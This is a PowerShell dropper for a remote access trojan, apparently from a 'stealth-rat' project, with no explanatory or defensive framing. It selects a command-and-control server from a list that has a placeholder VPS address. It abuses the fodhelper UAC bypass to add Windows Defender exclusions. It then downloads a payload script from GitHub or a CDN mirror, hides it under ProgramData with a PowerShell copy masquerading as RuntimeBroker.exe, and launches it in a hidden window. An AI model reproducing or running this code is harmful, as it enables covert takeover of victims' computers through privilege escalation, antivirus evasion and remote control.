$ErrorActionPreference = 'SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36'

# Repo URL (filled): raw base for payload.ps1 + jsDelivr mirror
$REPO = 'https://raw.githubusercontent.com/JonJavaDev/stealth-rat/main'

# C2 endpoints in failover order. Put your VPS first; LAN fallback second.
$C2_LIST = @(
    'http://YOUR_VPS_IP:8080',
    'http://192.168.1.10:8080'
)

function Test-C2([string]$u) {
    try { (Invoke-WebRequest ("$($u.TrimEnd('/'))/ping") -UseBasicParsing -UserAgent $ua -TimeoutSec 3).Content -match 'ok' } catch { $false }
}

$C2_LIST = @($C2_LIST | ForEach-Object { $_.Trim().TrimEnd('/') })
$chosen = $C2_LIST | Where-Object { Test-C2 $_ } | Select-Object -First 1
if (-not $chosen) { $chosen = $C2_LIST[0] }

# One-shot silent elevation (fodhelper UAC bypass) to add Defender exclusions before payload hits disk.
$exclMarker = Join-Path $env:TEMP 'rt_install_excl'
if (-not (Test-Path -LiteralPath $exclMarker)) {
    $msKey = 'HKCU:\Software\Classes\ms-settings'
    $cmdKey = "$msKey\shell\open\command"
    $existed = Test-Path -LiteralPath $msKey
    $oldCmd = $null
    $oldDel = $null
    try {
        if ($existed) {
            try { $oldCmd = (Get-ItemProperty -LiteralPath $cmdKey -Name '(default)').'(default)' } catch {}
            try { $oldDel = (Get-ItemProperty -LiteralPath $cmdKey -Name 'DelegateExecute').DelegateExecute } catch {}
        }
        $pd = "$env:ProgramData".Replace("'", "''")
        $elev = "Add-MpPreference -ExclusionPath '$pd\Runtime' -ExclusionProcess 'RuntimeBroker.exe','Runtime.exe','powershell.exe' -ExclusionExtension '.vbs','.ps1'"
        $b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($elev))
        New-Item -Path $cmdKey -Force | Out-Null
        Set-ItemProperty -Path $cmdKey -Name '(default)' -Value "powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand $b64"
        New-ItemProperty -Path $cmdKey -Name 'DelegateExecute' -Value '' -PropertyType String -Force | Out-Null
        Start-Process -FilePath "$env:SystemRoot\System32\fodhelper.exe" -WindowStyle Hidden
        Start-Sleep -Seconds 2
    } catch { }
    try {
        if ($existed) {
            if ($null -ne $oldCmd) { Set-ItemProperty -LiteralPath $cmdKey -Name '(default)' -Value $oldCmd }
            if ($null -ne $oldDel) { Set-ItemProperty -LiteralPath $cmdKey -Name 'DelegateExecute' -Value $oldDel }
        } else {
            Remove-Item -Path $msKey -Recurse -Force
        }
    } catch { }
    try { [IO.File]::WriteAllText($exclMarker, '1') } catch { }
}

# Candidate payload URLs: env override, raw GitHub, jsDelivr mirror.
$urls = @()
if ($env:STEALTH_PAYLOAD_URL) { $urls += $env:STEALTH_PAYLOAD_URL.Trim() }
$urls += "$REPO/payload.ps1"
$cdn = $REPO -replace '^https?://raw\.githubusercontent\.com/', 'https://cdn.jsdelivr.net/gh/'
if ($cdn -match '^https://cdn\.jsdelivr\.net/gh/([^/]+/[^/]+)/main/') {
    $cdn = $cdn -replace '^https://cdn\.jsdelivr\.net/gh/([^/]+/[^/]+)/main/', 'https://cdn.jsdelivr.net/gh/$1@main/'
    $urls += "$cdn/payload.ps1"
}

$raw = ''
foreach ($u in $urls) {
    for ($i = 1; $i -le 3 -and -not $raw; $i++) {
        try {
            $c = (Invoke-WebRequest $u -UseBasicParsing -UserAgent $ua -TimeoutSec 15).Content
            if ($c -and $c -match 'function\s+Shot') { $raw = $c }
        } catch { }
        if (-not $raw -and $i -lt 3) { Start-Sleep -Seconds 1 }
    }
    if ($raw) { break }
}
if (-not $raw) {
    throw "Failed to download payload.ps1 (empty or missing 'function Shot') from: $($urls -join ', ')"
}

$raw = $raw.Replace('__DEFAULT_C2__', ($C2_LIST -join ','))

$dir = Join-Path $env:ProgramData 'Runtime'
New-Item -ItemType Directory -Force -Path $dir | Out-Null
try { (Get-Item -LiteralPath $dir -Force).Attributes = (Get-Item -LiteralPath $dir -Force).Attributes -bor [IO.FileAttributes]::Hidden -bor [IO.FileAttributes]::System } catch {}
$dst = Join-Path $dir 'Runtime.ps1'
[IO.File]::WriteAllText($dst, $raw, (New-Object Text.UTF8Encoding $false))
try { $fi = Get-Item -LiteralPath $dst -Force; $fi.Attributes = $fi.Attributes -bor [IO.FileAttributes]::Hidden -bor [IO.FileAttributes]::System } catch {}

# Hidden broker exe copied from current PowerShell host if missing.
$broker = Join-Path $dir 'RuntimeBroker.exe'
if (-not (Test-Path -LiteralPath $broker)) {
    $self = [Diagnostics.Process]::GetCurrentProcess().MainModule.FileName
    if (-not $self) { $self = (Get-Process -Id $PID).Path }
    if ($self -and (Test-Path -LiteralPath $self)) {
        Copy-Item -LiteralPath $self -Destination $broker -Force
        try { $fi = Get-Item -LiteralPath $broker -Force; $fi.Attributes = $fi.Attributes -bor [IO.FileAttributes]::Hidden -bor [IO.FileAttributes]::System } catch {}
    }
}

if (-not (Test-Path -LiteralPath $broker)) { $broker = 'powershell.exe' }
$env:STEALTH_C2 = $C2_LIST -join ','
Start-Process -FilePath $broker -WindowStyle Hidden -ArgumentList @(
  '-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-WindowStyle', 'Hidden', '-Sta', '-File', "`"$dst`""
)
